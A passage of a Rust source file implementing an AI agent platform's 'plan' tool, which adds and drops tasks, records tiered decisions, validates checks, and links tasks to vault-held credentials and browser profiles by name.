//! plan: adds/drops tasks, records decisions, and sets the goal's status line in one commit.

use std::collections::{HashMap, HashSet};
use std::path::Path;

use chrono::NaiveDate;
use serde::Deserialize;
use serde_json::{Value, json};
use uuid::Uuid;

use super::{
    Ctx, Needs, Step, ToolErr, Tools, conv_goal, decision, ensure_no_internal_refs, err, goal_chat,
    goal_task, parse_args, refuse, refuse_unserved,
};
use crate::events;
use crate::forge::Git;
use crate::goals::browser_profiles;
use crate::goals::connection;
use crate::goals::contract::repository;
use crate::goals::guidance::Task;
use crate::goals::handoff::{self, Taker};
use crate::goals::node_tools;
use crate::goals::run_skills::{self, GatherError};
use crate::goals::session;
use crate::goals::worker;
use crate::goals::{
    self, CheckDirection, CheckOrigin, Content, Decision, GoalId, GoalTitle, NewDatedCheck,
    NewTask, NewTodo, OpenedBy, Origin, Outward, Proof, TaskKind, TodoId, steps,
};
use crate::memory::briefing;
use crate::permissions::mcp_oauth::{McpOAuthRuntime, Version};
use crate::permissions::secrets::{self, Secrets as _, SecretsError};
use crate::playbook::{self, Pair};
use crate::skills;
use crate::store::{self, AgentId, Transaction};
use crate::talk::attempts;
use crate::talk::tools::kind::pair;
use crate::talk::{self, Notice, point};

const BUDGET: usize = 4_000;
const RESULT_BUDGET: usize = 16_000;
// A control character can take six characters in the JSON result.
const PAGE_CHARS: usize = (BUDGET - 100) / 6;
const MAX_HANDOFFS: usize = 3;
const ABOVE: &str = "WITH RECURSIVE up AS (
        SELECT goal_id, agent, task_id, 0 AS depth FROM goals.goals WHERE goal_id = $1
        UNION ALL
        SELECT p.goal_id, p.agent, p.task_id, up.depth + 1
        FROM up JOIN goals.tasks t ON t.task_id = up.task_id JOIN goals.goals p ON p.goal_id = t.goal_id)
    SELECT agent FROM up WHERE depth > 0 ORDER BY depth";
const DUPLICATE_TITLE: &str = "SELECT lower(btrim(title)) FROM unnest($1::text[]) AS title
    GROUP BY 1 HAVING count(*) > 1
    UNION ALL
    SELECT lower(btrim(title)) FROM goals.tasks
    WHERE goal_id = $2 AND state = 'planned' AND task_id <> ALL($3::uuid[])
      AND lower(btrim(title)) IN (SELECT lower(btrim(name)) FROM unnest($4::text[]) AS name)
      AND (added_turn = $5 OR $6)
    LIMIT 1";
const ADDED: &str = "SELECT t.n, t.title, g.goal_id, t.task_id
    FROM goals.tasks t LEFT JOIN goals.goals g ON g.task_id = t.task_id
    WHERE t.task_id = ANY($1) ORDER BY t.n";
/// A task an earlier attempt at this turn's instruction saved under the same title, whatever became of it since: a
/// retry keeps the one it has (lina#827). `$4` holds the numbers already matched in this call.
const KEPT: &str = "SELECT n, title, state FROM goals.tasks
    WHERE goal_id = $1 AND added_turn = ANY($2) AND lower(btrim(title)) = lower(btrim($3)) AND n <> ALL($4)
    ORDER BY n LIMIT 1";
const KEPT_DECISION: &str = "SELECT EXISTS (SELECT FROM goals.decisions WHERE goal_id = $1 AND turn_id = ANY($2) AND sentence = $3)";
/// The to-dos earlier attempts opened for a kept decision on the person's ground, answered or not: crate::goals::drive::
/// task_held says how long they hold the call's tasks (lina#572).
const KEPT_GROUND: &str = "SELECT todo_id FROM goals.todos WHERE goal_id = $1 AND judgement AND what = $3
    AND split_part(once_key, ':', 1) = 'ground' AND split_part(once_key, ':', 2) = ANY($2::uuid[]::text[])";
const UNCITED: &str = "a decided entry by the person needs the message they said it in: give its id from the digest, or leave message out when it is their message of this turn; a choice they did not say is yours";
const DROP_UNCITED: &str = "dropping a task by the person needs the message where they withdrew it: give its id from the digest, or leave message out when it is their message of this turn";

#[derive(Deserialize)]
struct Arguments {
    read: Option<i32>,
    at: Option<usize>,
    #[serde(default)]
    add: Vec<Add>,
    #[serde(default)]
    drop: Vec<Removal>,
    #[serde(default)]
    decided: Vec<Decided>,
    line: Option<String>,
    expected: Option<String>,
    playbook: Option<Playbook>,
    #[serde(default)]
    profiles: Vec<NewProfile>,
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct NewProfile {
    name: String,
    #[serde(flatten)]
    account: Account,
}

/// The site and vault item that name one account. A profile is found by them alone.
#[derive(Clone, Deserialize, PartialEq, Eq, Hash)]
struct Account {
    #[serde(deserialize_with = "site")]
    site: String,
    item: String,
}

fn site<'de, D: serde::Deserializer<'de>>(d: D) -> Result<String, D::Error> {
    let raw = String::deserialize(d)?;
    browser_profiles::site(&raw).ok_or_else(|| {
        serde::de::Error::custom(format!(
            "the site of a browser profile is an https address with no path, like https://shop.example, and '{raw}' is not"
        ))
    })
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct TaskProfile {
    #[serde(flatten)]
    account: Account,
    #[serde(default)]
    headed: bool,
}

#[derive(Deserialize)]
struct Playbook {
    how: String,
    what: Option<String>,
    #[serde(default)]
    keep: Vec<i32>,
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct Add {
    review_of: Option<i32>,
    replaces: Option<i32>,
    title: String,
    purpose: String,
    done_when: String,
    kind: AddKind,
    repo: Option<String>,
    base: Option<String>,
    brief: String,
    tool: Option<String>,
    agent: Option<String>,
    #[serde(default)]
    skills: Vec<String>,
    #[serde(default)]
    after: Vec<i32>,
    #[serde(default)]
    waits_on: Option<Vec<String>>,
    waits_for_connection: Option<Connection>,
    #[serde(default)]
    needs: Value,
    #[serde(default)]
    secrets: Vec<secrets::Entry>,
    #[serde(default)]
    proof: Vec<Proof>,
    #[serde(default)]
    outward: Vec<Outward>,
    #[serde(default)]
    paths: Vec<String>,
    #[serde(default)]
    at_delivery: bool,
    #[serde(default)]
    outputs: Vec<goals::Output>,
    #[serde(default)]
    uses: Vec<goals::Uses>,
    #[serde(default)]
    order_only: Vec<i32>,
    run_when: Option<goals::RunWhen>,
    profile: Option<TaskProfile>,
}

/// An MCP server on the agent's list and the owner's label of its account.
#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct Connection {
    route: String,
    account: Option<String>,
    /// As [`find_connections`] found it.
    #[serde(skip)]
    now: Option<Version>,
}

#[derive(Deserialize)]
#[serde(rename_all = "lowercase")]
enum AddKind {
    Code,
    Research,
    Operations,
    Timetable,
    Other,
}

#[derive(Deserialize)]
struct Removal {
    task: i32,
    why: String,
    #[serde(default)]
    by: By,
    message: Option<i64>,
}

#[derive(Deserialize)]
struct Decided {
    said: String,
    tier: i16,
    why: Option<String>,
    #[serde(default)]
    by: By,
    message: Option<i64>,
    check: Option<CheckSpec>,
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct CheckSpec {
    what: String,
    direction: DirectionArg,
    threshold: String,
    unit: String,
    due_date: String,
}

#[derive(Clone, Copy, Deserialize)]
#[serde(rename_all = "snake_case")]
enum DirectionArg {
    Above,
    Below,
    AtLeast,
    AtMost,
    Equals,
}

impl DirectionArg {
    fn into_direction(self) -> CheckDirection {
        match self {
            Self::Above => CheckDirection::Above,
            Self::Below => CheckDirection::Below,
            Self::AtLeast => CheckDirection::AtLeast,
            Self::AtMost => CheckDirection::AtMost,
            Self::Equals => CheckDirection::Equals,
        }
    }
}

fn parse_check_spec(spec: &CheckSpec) -> Result<goals::ParsedCheck, Value> {
    let what = spec.what.trim();
    ensure!(!what.is_empty(), "decided check needs a non-empty what");
    let unit = spec.unit.trim();
    ensure!(!unit.is_empty(), "decided check needs a non-empty unit");
    let threshold = spec.threshold.trim();
    let digits = threshold.strip_prefix('-').unwrap_or(threshold);
    let mut parts = digits.split('.');
    let int_part = parts.next().unwrap_or("");
    let frac_part = parts.next();
    let valid_num = !int_part.is_empty()
        && int_part.bytes().all(|b| b.is_ascii_digit())
        && frac_part.is_none_or(|f| !f.is_empty() && f.bytes().all(|b| b.is_ascii_digit()))
        && parts.next().is_none()
        && threshold.parse::<f64>().is_ok_and(f64::is_finite);
    ensure!(
        valid_num,
        "decided check threshold must be a finite decimal number"
    );
    let raw_date = spec.due_date.trim();
    ensure!(
        !raw_date.starts_with("0000"),
        "decided check due_date must be a valid YYYY-MM-DD date"
    );
    let due_date = NaiveDate::parse_from_str(raw_date, "%Y-%m-%d")
        .map_err(|_| err("decided check due_date must be a valid YYYY-MM-DD date"))?;
    Ok(goals::ParsedCheck {
        what: what.to_owned(),
        direction: spec.direction.into_direction(),
        threshold: threshold.to_owned(),
        unit: unit.to_owned(),
        due_date,
    })
}

#[derive(Clone, Copy, Default, Deserialize, PartialEq)]
#[serde(rename_all = "lowercase")]
enum By {
    #[default]
    Agent,
    Person,
}

pub fn register(tools: &mut Tools, needs: &Needs) {
    let table = playbook::table();
    let how: Vec<&str> = table.how.iter().map(|how| how.key.as_str()).collect();
    let what: Vec<&str> = table.what.iter().map(|what| what.key.as_str()).collect();
    let mut playbook = obj!({
        "how": {"type": "string", "enum": how, "description": "The method, by its key"},
        "what": {"type": "string", "enum": what, "description": "The target, by its key. Leave it out when there is none."},
        "keep": {"type": "array", "items": {"type": "integer"}, "description": "The numbers of the tasks whose result holds by the corrected criteria too, compared with the goal and its sources as they stand now"}
    }, "how");
    playbook["description"] = json!(
        "Only when the person corrects what the goal is done to or how: the target and method they meant. The result gives their criteria, which stand in for the ones in this turn's digest, and in recheck the tasks whose proof no longer counts. Every task not in keep needs fresh proof: plan one that replaces it, and drop it first when it is still planned. Also clears a task you find still holds, with the same target and method and its number in keep."
    );
    let ctx = (
        Ctx::new(needs),
        needs.services.home.clone(),
        needs.role.to_owned(),
        needs.services.secrets.clone(),
        needs.services.forge.clone(),
        needs.services.mcp_oauth.clone(),
    );
    let mut task = obj!({
                    "title": {"type": "string", "description": "A short title of the task"},
                    "purpose": {"type": "string", "description": "What the task is for, in the person's words, apart from the check in done_when"},
                    "done_when": {"type": "string", "description": "A condition for review or one JSON check as text, e.g. {\"nonempty_files\":[\"report.md\"]} or {\"command\":{\"argv\":[\"make\",\"test\"],\"then\":[[\"make\",\"lint\"]],\"timeout_secs\":30}}. Put every additional check in then, one argument list per test proof in order. Omit then for one command. Optional stdout pattern applies to the first command. Also forge_checks (names), file (path, optional sha256 and json with field and value), url (url, status, optional body pattern), or all (2 to 4 file or url checks that must all pass)."},
                    "proof": {
                        "type": "array",
                        "minItems": 1,
                        "description": "What the result must bring, numbered in this order; the worker answers each number in its result, and accept is refused without it",
                        "items": obj!({
                            "kind": {"type": "string", "enum": ["test", "source", "picture", "file", "branch"], "description": "test: use a command check in done_when. Report passed N, failed 0, by COMMAND with N > 0. The core must observe that exact command pass on this run. source: where and when values from the web or a file were read, never a push, a commit or a diff. picture: an uploaded image. file: another uploaded file. branch: the pushed branch of a code task on a repository of the person's Forge. The node pushes after the worker's report, so the core itself checks the head, changes and pull request in its Forge record and the worker reports nothing for it."},
                            "what": {"type": "string", "description": "Which one, e.g. 'the date tests of the parser pass'. For a source on a code task, name the material as 'web: release notes' or 'upload: rates.csv'. The node checks local playbook steps and skips in the memo's Steps section. Keep them out of proof."}
                        }, "kind", "what")
                    },
                    "outward": {"type": "array", "items": {"type": "string", "enum": ["push", "pull_request", "comment"]}, "description": "The outward steps the task allows; none when left out. It allows and approves nothing by itself: the rules of the run and the person's approval still decide each step. Not on a part handed to an agent"},
                    "kind": {"type": "string", "enum": ["code", "research", "operations", "other"], "description": "Use code for a branch checked by its forge, research for a sourced report, operations for a checked change to a running service (requires change.md, health-before.json and health-after.json), other for remaining work including plain file tasks."},
                    "replaces": {"type": "integer", "minimum": 1, "description": "Number of the done or dropped task whose promised result needs fresh proof. Drop pending work in this call. Repeat its purpose. For an owner's file correction cite their decision in this call, use a file condition checking the corrected content, and upload that file."},
                    "repo": {"type": "string", "description": "The repository of a code task, as the work machine clones it with git: a URL or a path, e.g. 'https://example.com/owner/name.git', or the name of one of the person's areas for its repository on their Forge. A bare 'owner/name' is not cloneable. An address with a password, a token or another sign-in is refused: the work machine is signed in to Git by its owner"},
                    "base": {"type": "string", "description": "The branch a code task starts from; the default branch when left out"},
                    "paths": {"type": "array", "items": {"type": "string"}, "description": "For a code task: the only files and folders, from the repository root, its branch may change, e.g. 'src/parser/' or 'docs/parser.md'; any when left out. A branch that changes another file, or moves one in or out of them, is rejected and comes back to you"},
                    "at_delivery": {"type": "boolean", "description": "Only with a url done_when check on a direct task: set true when the page is mutable and promised to still match at goal delivery. Leave false or omitted for snapshots, files, commands, and receipts of earlier submissions."},
                    "brief": {"type": "string", "description": "Everything the worker needs, since it reads nothing else: what to do, where, and what to leave. For code on the person's Forge leave out any push or pull request, even one the person asked for: the node does both after the worker's report, and the branch proof covers them"},
                    "skills": {"type": "array", "items": {"type": "string"}, "description": "Only for an explicit multi-model request from the [LINA skills] index: arena, swarm or interrogate."},
                    "tool": {"type": "string", "description": "A machine tool the work needs, one a joined machine offers as proven, e.g. 'transcribe'; left out, the worker engine runs it. An outside coding app named here is replaced by the engine; an external agent ('omo', for long orchestration) runs as named, on a machine that enabled it, and only when named"},
                    "agent": {"type": "string", "description": "The id of another agent that takes this part as a goal of its own; only with kind 'other', and with no tool, after, uses or order_only. Never an agent that handed this goal's work down to you, and a chain goes at most three hand-offs deep"},
                    "after": {"type": "array", "items": {"type": "integer"}, "description": "The numbers of the tasks that must be done first. Name each one in uses or in order_only too"},
                    "waits_on": {"type": "array", "items": {"type": "string"}, "description": "Held judgements this task waits on: the said text of an agent tier 3 decided entry (in this call or an earlier call on this goal) or a judgement to-do id. Pass [] only when this task does not depend on any judgement in this call; leave it out when unclear, and the task waits on every judgement this call opens or reuses."},
                    "needs": {
                        "type": "object",
                        "description": "What the machine that runs it must have; left out, any machine. Not on a handed part",
                        "properties": {
                            "os": {"type": "string", "enum": ["linux", "macos"]},
                            "memory": {"type": "integer", "description": "The least memory of the machine, in MiB"},
                            "gpu_memory": {"type": "integer", "description": "The least memory of the one GPU the run holds, in MiB"},
                            "gpu_vendor": {"type": "string", "enum": ["nvidia", "amd", "apple"], "description": "The GPU vendor the run requires"},
                            "permissions": {"type": "array", "items": {"type": "string", "enum": ["screen_recording", "accessibility"]}},
                            "steady": {"type": "boolean", "description": "true for a run of hours: a machine that does not go away or restart without warning"},
                            "fast_link": {"type": "boolean", "description": "true for work that moves large files"},
                            "preview": {"type": "boolean", "description": "Set to true only if the person asked to preview this task's web result during the run. Otherwise omit it."}
                        },
                        "additionalProperties": false
                    },
                    "secrets": {
                        "type": "array",
                        "description": "The vault items the run needs, by name; its tool reads each value from a variable. Not on a part handed to an agent",
                        "items": obj!({
                            "item": {"type": "string", "description": "The item's title in the vault"},
                            "field": {"type": "string", "description": "The field's label in the item, e.g. 'password'"},
                            "env": {"type": "string", "description": "The variable the tool reads the value from, in capital letters, digits and _, e.g. 'SERVICE_TOKEN'"},
                            "file": {"type": "boolean", "description": "Not supported: a run is given values only in variables, so a part that asks for a file does not start"}
                        }, "item", "field", "env")
                    }
    }, "title", "purpose", "done_when", "proof", "kind", "brief");
    task["properties"]["profile"] = obj!({
        "site": {"type": "string", "description": "The https address the account signs in to, with no path"},
        "item": {"type": "string", "description": "The title of the account's vault item"},
        "headed": {"type": "boolean", "description": "true only when the site does not work without a browser window. One run at a time on a machine has one"}
    }, "site", "item");
    task["properties"]["profile"]["description"] = json!(
        "For work on a site as a signed-in account of the person: the browser that keeps this account's sign-in. Runs on one account take turns. A profile that is not there is refused: make it in profiles, in the same call or before"
    );
    task["properties"]["review_of"] = json!({"type": "integer", "minimum": 1, "description": "For a read-only diff review use kind other and the accepted code task number. The core supplies the diff. Omit repo, base, tool and outward. Require file proof and done_when {\"nonempty_files\":[\"review.md\"]}. For a replacement also set replaces to the prior review task."});
    task["properties"]["outputs"] = json!({
        "type": "array",
        "description": "Fields the run must record for later tasks, read by the core and never by a model. The run writes them to outputs.json and is sent back when one is missing or has another type. Not on a part handed to an agent",
        "items": obj!({
            "name": {"type": "string", "description": "Lowercase letters, digits and _, e.g. 'approved'"},
            "type": {"type": "string", "enum": ["boolean", "integer", "string"]},
            "values": {"type": "array", "items": {"type": "string"}, "description": "For a string: the only texts it may hold. With one text it is the verdict of a check: name the passing text alone, and any other verdict leaves the task undone and holds the tasks after it"}
        }, "name", "type")
    });
    task["properties"]["uses"] = json!({
        "type": "array",
        "description": "What the result takes from tasks in after. The core compares it with a field of this task's own outputs, and a run whose field differs is sent back, whatever its report says. Give output or file, not both. Not on a part handed to an agent, nor of its result",
        "items": obj!({
            "task": {"type": "integer", "minimum": 1, "description": "The number of a task that is also in after"},
            "output": {"type": "string", "description": "One of that task's outputs, which field must repeat"},
            "file": {"type": "string", "description": "One of that task's files, whose SHA-256 field must hold; then field is a string"},
            "field": {"type": "string", "description": "The field of this task's own outputs"}
        }, "task", "field")
    });
    task["properties"]["order_only"] = json!({"type": "array", "items": {"type": "integer"}, "description": "The tasks in after that this one only waits for, taking nothing from their result. The run is given none of their files. A task that checks what a part handed to an agent brought names that part here and declares a verdict in outputs, and a task that uses the result comes after the check; the check's brief gets what that agent reported"});
    let mut run_when = obj!({
        "task": {"type": "integer", "minimum": 1, "description": "The number of a task that is also in after"},
        "field": {"type": "string", "description": "One of that task's outputs"},
        "equals": {"type": ["boolean", "integer", "string"], "description": "The value the field must hold"}
    }, "task", "field", "equals");
    run_when["description"] = json!(
        "Start the task only when a field an earlier task recorded holds this value. When it holds another one, the core skips this task and every task after it, and the goal can end without them."
    );
    task["properties"]["run_when"] = run_when;
    let mut connection = obj!({
        "route": {"type": "string", "description": "The connection's exact name"},
        "account": {"type": "string", "description": "Its account label; the one it has when left out"}
    }, "route");
    connection["description"] = json!(
        "Only for a task that must not start before a connection of yours works. The person signs in if it needs that, then you make one read through it with a read-only tool, here or in your own conversation: that read starts the task, and a sign-in, an answer, another agent's read or a subagent's read does not. A connection holds nothing if your last read through it since its sign-in worked. The worker itself gets no connection. Not on a part handed to an agent."
    );
    task["properties"]["waits_for_connection"] = connection;
    tools.add(
        "plan",
        "Change the goal's plan: add tasks, drop planned ones, record what is decided, and set your one line on where the goal stands. Plan in stages: add what can start now, and plan the next stage when you are woken with nothing pending. A task starts by itself once every task in its `after` is done; a task that replaces one of them stands in for it. Every task names in `proof` what its result must bring, and its run is accepted only with it. Name a task's skills from the [LINA skills] note; a name that is not in that note is refused, and no run is made. A task whose run needs a credential names the vault item in `secrets`, never its value. Give at least one of add, drop, decided, expected, playbook or line. To read a task and its results instead, give only read and optionally at.",
        obj!({
            "add": {
                "type": "array",
                "description": "New tasks, numbered after the goal's last one in this order",
                "items": task
            },
            "drop": {
                "type": "array",
                "description": "Planned tasks to drop; a dropped task never runs, and its run on the way is cancelled",
                "items": obj!({
                    "task": {"type": "integer", "description": "The task's number"},
                    "why": {"type": "string", "description": "Why it is dropped"},
                    "by": {"type": "string", "enum": ["agent", "person"], "description": "agent, the default: your choice. person: the person explicitly withdrew this requirement"},
                    "message": {"type": "integer", "description": "With by person, the id of the person's message withdrawing it, as the digest gives it; left out, their message of this turn"}
                }, "task", "why")
            },
            "decided": {
                "type": "array",
                "description": "What is now decided, one fact each, kept for every later turn as yours or the person's",
                "items": obj!({
                    "said": {"type": "string", "description": "The decision in one sentence"},
                    "tier": {"type": "integer", "enum": [1, 2, 3], "description": "1: yours by itself (wording, small fixes, the how); 2: proxy judgment worth noting and easy to undo, and the core tells the person `said` as a notice; 3: the approval floor (spending money, what reaches other people or public channels, what a backup cannot undo) and what a thing is"},
                    "why": {"type": "string", "description": "What your decision on the approval floor or on what a thing is rests on and what changes if it is wrong, in one or two sentences; the person reads it when the goal ends. Required for those, none otherwise"},
                    "by": {"type": "string", "enum": ["agent", "person"], "description": "agent, the default: your choice. person: the person said it"},
                    "message": {"type": "integer", "description": "With by person, the id of the person's message it was said in, as the digest gives it; left out, their message of this turn"},
                    "check": obj!({
                        "what": {"type": "string", "description": "What outcome to check on the due date"},
                        "direction": {"type": "string", "enum": ["above", "below", "at_least", "at_most", "equals"], "description": "Comparison direction"},
                        "threshold": {"type": "string", "description": "Finite decimal threshold, e.g. '200' or '82.5'"},
                        "unit": {"type": "string", "description": "Unit for the threshold, e.g. 'users', 'dollars', or '%'"},
                        "due_date": {"type": "string", "description": "ISO date YYYY-MM-DD when the check becomes due"}
                    }, "what", "direction", "threshold", "unit", "due_date")
                }, "said", "tier")
            },
            "profiles": {
                "type": "array",
                "description": "Browser profiles to make, one for each account of a site that a task needs signed in for the first time. An account that has one keeps it. The person sets nothing up",
                "items": obj!({
                    "name": {"type": "string", "description": "A short name, e.g. 'work mail'"},
                    "site": {"type": "string", "description": "The https address the account signs in to, with no path"},
                    "item": {"type": "string", "description": "The title of the account's vault item"}
                }, "name", "site", "item")
            },
            "read": {"type": "integer", "minimum": 1, "description": "Task number in this goal. Read the next page by passing next as at."},
            "at": {"type": "integer", "minimum": 0, "description": "Character offset for read, starting at zero."},
            "line": {"type": "string", "description": "One sentence on where the goal stands, in the person's terms and language, which the person sees on it; name no tool, machine, path or command"},
            "expected": {"type": "string", "description": "The goal's expected line: one concrete example of what done looks like, with the person's figures or names. Set it when you first plan; replace it only when the person corrects what done looks like"},
            "playbook": playbook
        }),
        Step::Goal,
        Some(RESULT_BUDGET),
        |args| format!("+{} -{}", args["add"].as_array().map_or(0, Vec::len), args["drop"].as_array().map_or(0, Vec::len)),
        ctx,
        |(ctx, home, role, vault, forge, oauth), args, _| async move {
            let mut arguments = parse_args::<Arguments>("plan", args)?;
            let has_op = !arguments.add.is_empty() || !arguments.drop.is_empty() || !arguments.decided.is_empty() || arguments.expected.is_some() || arguments.playbook.is_some() || arguments.line.is_some() || !arguments.profiles.is_empty();
            if let Some(n) = arguments.read {
                ensure!(!has_op, "read a task separately from changing the plan");
                let at = arguments.at.unwrap_or(0);
                return Ok(ctx.tx(async |tx| {
                    let goal = conv_goal(tx, ctx.conv).await?;
                    let Some(text) = session::read_task(tx, goal.id, n).await? else {
                        return refuse(format!("the goal has no task {n}"));
                    };
                    let mut chars = text.chars().skip(at);
                    let page: String = chars.by_ref().take(PAGE_CHARS).collect();
                    let next = chars.next().map(|_| at + PAGE_CHARS);
                    Ok(json!({"task": n, "text": page, "next": next}))
                }).await);
            }
            ensure!(arguments.at.is_none(), "at needs a task number in read");
            ensure!(has_op, "plan needs at least one of add, drop, decided, expected, playbook, profiles or line");
            ensure!(arguments.profiles.iter().all(|p| !p.name.trim().is_empty()), "every browser profile needs a name");
            let blank = arguments.expected.as_deref().is_some_and(|e| e.trim().is_empty());
            ensure!(!blank, "plan's expected is one concrete example of what done looks like; leave it out to keep the current line");
            let playbook = match &arguments.playbook {
                Some(p) => Some((pair(&p.how, p.what.as_deref())?, p.keep.as_slice())),
                None => None,
            };
            let agent_skills = if arguments.add.iter().any(|t| !t.skills.is_empty()) {
                ctx.store
                    .scoped(&ctx.agent, async |tx| {
                        goals::agent_skills::list_active_store(tx).await
                    })
                    .await
                    .map_err(|e| err(e.to_string()))?
            } else {
                Vec::new()
            };
            let mut add = tasks_with_agent(&arguments.add, &agent_skills)?;
            find_connections(&mut arguments.add, &ctx, oauth.as_deref()).await?;
            let dec_ok = arguments.decided.iter().all(|d| !d.said.trim().is_empty() && (1..=3).contains(&d.tier));
            ensure!(dec_ok, "every decided entry needs said and a tier of 1, 2 or 3");
            let miss_why = arguments.decided.iter().any(|d| d.by == By::Agent && d.tier == 3 && d.why.as_deref().is_none_or(|w| w.trim().is_empty()));
            ensure!(!miss_why, "a decided entry on the approval floor or on what a thing is needs why: what the decision rests on and what changes if it is wrong, in one or two sentences");
            let dec_checks: Vec<Option<goals::ParsedCheck>> = arguments
                .decided
                .iter()
                .map(|d| d.check.as_ref().map(parse_check_spec).transpose())
                .collect::<Result<_, _>>()?;
            ensure!(arguments.drop.iter().all(|r| !r.why.trim().is_empty()), "every dropped task needs a why");
            join_skills_with_agent(&home, &role, &mut add, &agent_skills)?;
            let mut asked: Vec<&str> = Vec::new();
            let items = add.iter().flat_map(|t| &t.secrets).map(|e| &e.item);
            for item in items.chain(arguments.profiles.iter().map(|p| &p.account.item)) {
                if asked.contains(&item.as_str()) { continue; }
                asked.push(item);
                let v = vault.as_deref().ok_or_else(|| err(SecretsError::Off.to_string()))?;
                v.list(Some(item)).await.map_err(|e| err(e.to_string()))?;
            }
            Ok(ctx.tx(async |tx| change(tx, &ctx, &arguments, &add, &dec_checks, playbook, forge.as_deref()).await).await)
        },
    );
}

/// Finds the connection each task waits for among the agent's own and fills in its account and how it is now.
async fn find_connections(
    add: &mut [Add],
    ctx: &Ctx,
    oauth: Option<&McpOAuthRuntime>,
) -> Result<(), Value> {
    if add.iter().all(|task| task.waits_for_connection.is_none()) {
        return Ok(());
    }
    let oauth = oauth.ok_or_else(|| err("connections are not available here"))?;
    let mut listed = crate::services::mcp::connections(oauth, &ctx.store)
        .await
        .map_err(|_| err("your connections cannot be read now, so no task can wait for one"))?;
    listed.retain(|one| one.row["agent"] == ctx.agent.as_str());
    for task in add {
        let Some(wanted) = &mut task.waits_for_connection else {
            continue;
        };
        let Some(found) = listed.iter().find(|one| one.row["route"] == wanted.route) else {
            let names: Vec<&str> = listed
                .iter()
                .filter_map(|one| one.row["route"].as_str())
                .collect();
            return Err(err(format!(
                "waits_for_connection of '{}' names '{}', which is not a connection of yours; you have: {}",
                task.title,
                wanted.route,
                if names.is_empty() {
                    "none".to_owned()
                } else {
                    names.join(", ")
                }
            )));
        };
        let row = &found.row;
        if let Some(why) = row["unusable"].as_str() {
            return Err(err(format!(
                "the connection '{}' of '{}' cannot be used: {why}",
                wanted.route, task.title
            )));
        }
        let account = row["account"].as_str();
        ensure!(
            wanted.account.is_none() || wanted.account.as_deref() == account,
            format!(
                "the connection '{}' of '{}' has the account {}",
                wanted.route,
                task.title,
                account.unwrap_or("none")
            )
        );
        wanted.account = account.map(str::to_owned);
        wanted.now = found.now.clone();
    }
    Ok(())
}

async fn change(
    tx: &Transaction<'_>,
    ctx: &Ctx,
    args: &Arguments,
    add: &[NewTask],
    dec_checks: &[Option<goals::ParsedCheck>],
    playbook: Option<(Pair, &[i32])>,
    forge: Option<&Git>,
) -> Result<Value, ToolErr> {
    let goal = conv_goal(tx, ctx.conv).await?;
    let gstate = &goal.state;
    ensure!(
        gstate == "open",
        format!("the goal is {gstate}: ask to resume it with goal_set first")
    );
    let mut dropped = Vec::new();
    for r in &args.drop {
        dropped.push((goal_task(tx, goal.id, r.task).await?, r.why.as_str()));
    }
    for n in playbook.iter().flat_map(|(_, keep)| *keep) {
        goal_task(tx, goal.id, *n).await?;
    }
    // Validate everything before mutating so a refused call commits no partial plan changes.

    if add.iter().any(|t| matches!(t.kind, TaskKind::Code { .. })) {
        let areas = goals::area_repos(tx).await?;
        for task in add {
            let TaskKind::Code { repo, .. } = &task.kind else {
                continue;
            };
            ensure!(
                !areas.contains(repo)
                    || forge.is_some_and(|git| git.served(repo, &areas).is_some()),
                format!(
                    "'{repo}' is an area whose repository the core cannot hand to work machines, which it does only from a Forge on its own machine: give the repository's address"
                )
            );
            ensure!(
                !names_branch(&task.proof)
                    || forge.is_some_and(|git| git.area_named(repo, &areas).is_some()),
                format!(
                    "the repository of '{}' is not one of the person's Forge, so the core keeps no record of its push: leave the branch proof out",
                    task.title
                )
            );
        }
    }

    let named: Vec<_> = args
        .add
        .iter()
        .filter_map(|t| t.tool.as_deref())
        .filter(|t| !node_tools::outside(t))
        .collect();
    if !named.is_empty() {
        let offers = crate::nodes::proven_tools(tx).await?;
        let mut proven: Vec<String> = offers.into_iter().map(|(_, tool, _)| tool).collect();
        proven.sort();
        proven.dedup();
        if let Some(tool) = named.into_iter().find(|t| !proven.iter().any(|o| o == t)) {
            let offered = if proven.is_empty() {
                "none".to_owned()
            } else {
                proven.join(", ")
            };
            return refuse(format!(
                "no joined machine offers the tool {tool} as proven; the proven tools: {offered}. Name one of them, or leave tool out"
            ));
        }
    }
    let (accounts, new_profiles) = accounts(tx, args).await?;
    // A turn that retries an instruction an earlier turn already read keeps what that turn saved (lina#827).
    let tried = attempts::earlier(tx, &goal.agent, ctx.turn, ctx.conv).await?;
    let mut kept = Vec::new();
    let mut fresh = Vec::with_capacity(add.len());
    let mut fresh_waits = Vec::with_capacity(add.len());
    let mut fresh_connections = Vec::with_capacity(add.len());
    for (task, raw) in add.iter().zip(&args.add) {
        let matched: Vec<i32> = kept
            .iter()
            .map(|k: &Value| k["n"].as_i64().unwrap_or_default() as i32)
            .collect();
        let row = if tried.is_empty() {
            None
        } else {
            tx.query_opt(KEPT, &[&goal.id.0, &tried, &task.title, &matched])
                .await?
        };
        match row {
            Some(r) => kept.push(json!({"n": r.get::<_, i32>(0), "title": r.get::<_, &str>(1), "state": r.get::<_, &str>(2)})),
            None => {
                let mut task = task.clone();
                task.needs.browser =
                    raw.profile
                        .as_ref()
                        .map(|p| browser_profiles::Need {
                            headed: p.headed,
                            ..accounts[&p.account]
                        });
                fresh.push(task);
                fresh_waits.push(raw.waits_on.as_deref());
                fresh_connections.push(raw.waits_for_connection.as_ref());
            }
        }
    }
    let add = fresh.as_slice();
    if add
        .iter()
        .any(|t| t.needs.replaces.is_some() || t.needs.review_of.is_some())
    {
        tx.execute(events::LOCK, &[]).await?;
    }
    for task in add {
        let Some(source) = task.needs.review_of else {
            continue;
        };
        ensure!(
            forge.is_some()
                && goals::run_after::submitted(tx, goal.id, source)
                    .await?
                    .is_some(),
            format!(
                "review_of needs an accepted code task with a checked Forge diff in this goal. Verify task {source} first."
            )
        );
        if let Some(row) = tx
            .query_opt(
                "SELECT t.n, t.purpose FROM goals.tasks t
             WHERE t.goal_id = $1 AND t.needs->>'review_of' = $2
               AND (t.state = 'dropped' OR t.recheck OR t.n = ANY($3))
               AND NOT EXISTS (SELECT FROM goals.tasks newer WHERE newer.goal_id = t.goal_id
                   AND newer.needs->>'replaces' = t.n::text)
             ORDER BY (t.n = $4) DESC, t.n LIMIT 1",
                &[
                    &goal.id.0,
                    &source.to_string(),
